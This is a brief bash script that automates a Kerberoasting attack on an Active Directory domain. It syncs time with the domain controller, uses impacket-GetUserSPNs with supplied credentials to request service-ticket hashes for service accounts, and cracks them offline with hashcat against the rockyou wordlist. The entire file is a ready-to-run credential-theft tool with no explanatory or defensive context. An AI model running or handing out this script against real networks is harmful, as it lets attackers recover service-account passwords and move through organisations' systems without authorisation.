#!/bin/bash

CURRENT_DATE=$(date +%Y-%m-%d)
DOMAIN=""
USERNAME=""
PASSWORD=""
DC_IP=""
OUTPUT_FILE="kerberoast_$CURRENT_DATE.txt"
DEFAULT_WORDLIST="/usr/share/wordlists/rockyou.txt"
WORDLIST=""

while getopts "hd:u:p:i:w:" opt; 
do
	case $opt in 
		h) echo "Usage: $0 [-d Domain] [-u Username] [-p Password] [-i DC IP] [-w wordlist]"
		exit 1;;
		d) DOMAIN="$OPTARG";;
		u) USERNAME="$OPTARG";;
		p) PASSWORD="$OPTARG";;
		i) DC_IP="$OPTARG";;
		w) WORDLIST="$OPTARG";;
	esac
done	

if [ "$#" -lt 4 ]
then
	exit 1
fi

request_spn() {

faketime "$(sudo ntpdate -q $DC_IP | awk '{print $1, $2}')" impacket-GetUserSPNs "$DOMAIN"/"$USERNAME":"$PASSWORD" -dc-ip $DC_IP -request -outputfile "$OUTPUT_FILE"

}

crack_hash() {

	if [ -n "$WORDLIST" ]
	then		
		hashcat -m 13100 "$OUTPUT_FILE" "$WORDLIST"
	else
		hashcat -m 13100 "$OUTPUT_FILE" "$DEFAULT_WORDLIST"
	fi
}

main() {
	request_spn
	crack_hash
}

main